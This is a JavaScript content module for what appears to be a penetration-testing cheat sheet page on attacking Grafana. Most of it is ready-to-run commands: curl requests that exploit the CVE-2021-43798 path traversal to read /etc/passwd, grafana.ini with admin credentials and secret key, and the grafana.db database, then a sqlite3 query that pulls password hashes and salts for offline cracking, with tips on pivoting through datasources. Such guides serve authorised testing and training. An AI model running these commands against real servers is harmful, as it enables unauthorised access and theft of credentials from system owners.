import { h2, h3, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'cms/grafana',
  title: 'Grafana',
  eyebrow: 'curl /api/health',
  lead: 'Grafana dashboards often run on 3000. Grab the version, check for the classic path-traversal, then pivot through datasources.',
  body: [
    h2('Identify'),
    cmd('curl -s http://$target_ip:3000/api/health', { note: 'returns version' }),
    cmd('curl -s http://$target_ip:3000/login | grep -i version'),

    h2('CVE-2021-43798 — pre-auth path traversal'),
    p('Grafana 8.0.0–8.3.0 lets an unauthenticated user read files via a plugin path. Read config and the DB:'),
    cmd('curl --path-as-is "http://$target_ip:3000/public/plugins/alertlist/../../../../../../../../etc/passwd"'),
    cmd('curl --path-as-is "http://$target_ip:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini"'),
    cmd('curl --path-as-is "http://$target_ip:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db" -o grafana.db'),
    note('`grafana.ini` holds `admin_user`/`admin_password` and the `secret_key`; `grafana.db` holds users and datasource credentials (decryptable with the secret_key).'),

    h2('Authenticated pivot'),
    p('With admin access, datasources are a pivot: a SQL datasource (MySQL/Postgres/MSSQL) lets you run queries against the backend DB, and SQLite datasources can sometimes be pointed at arbitrary files.'),
    cmd('searchsploit grafana'),

    h2('Loot & crack'),
    p('Grafana stores password hashes as PBKDF2 (sha256) — extract user+salt+hash from `grafana.db` and crack offline.'),
    cmd('sqlite3 grafana.db "select login,password,salt from user;"'),
  ],
};
